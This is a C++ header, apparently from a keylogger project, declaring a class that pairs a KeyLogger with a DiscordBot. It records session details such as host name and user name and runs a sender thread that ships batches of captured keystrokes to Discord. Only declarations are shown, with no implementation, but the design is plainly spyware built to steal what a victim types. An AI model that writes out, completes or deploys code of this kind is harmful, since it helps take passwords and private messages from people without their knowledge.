#pragma once
#include "KeyLogger.h"
#include "DiscordBot.h"
#include <thread>
#include <atomic>
#include <string>
#include <vector>

class DiscordBotLogger {
private:
    KeyLogger keyLogger;
    DiscordBot discordBot;
    std::atomic<bool> running;
    HANDLE senderThread;

    // Estado de la sesión de captura
    std::string sessionId;
    std::string hostName;
    std::string userName;
    ULONGLONG startedAt;
    unsigned batchSeq;

public:
    DiscordBotLogger();
    ~DiscordBotLogger();

    bool Initialize(const char* cmdLine);
    void Run();

private:
    static DWORD WINAPI SenderThreadProcStatic(LPVOID lpParam);
    DWORD SenderThread();
    void OnKeyMessage(const std::string& message);

    bool SendSessionStart();
    bool SendBatch();
    std::string Elapsed() const;
};
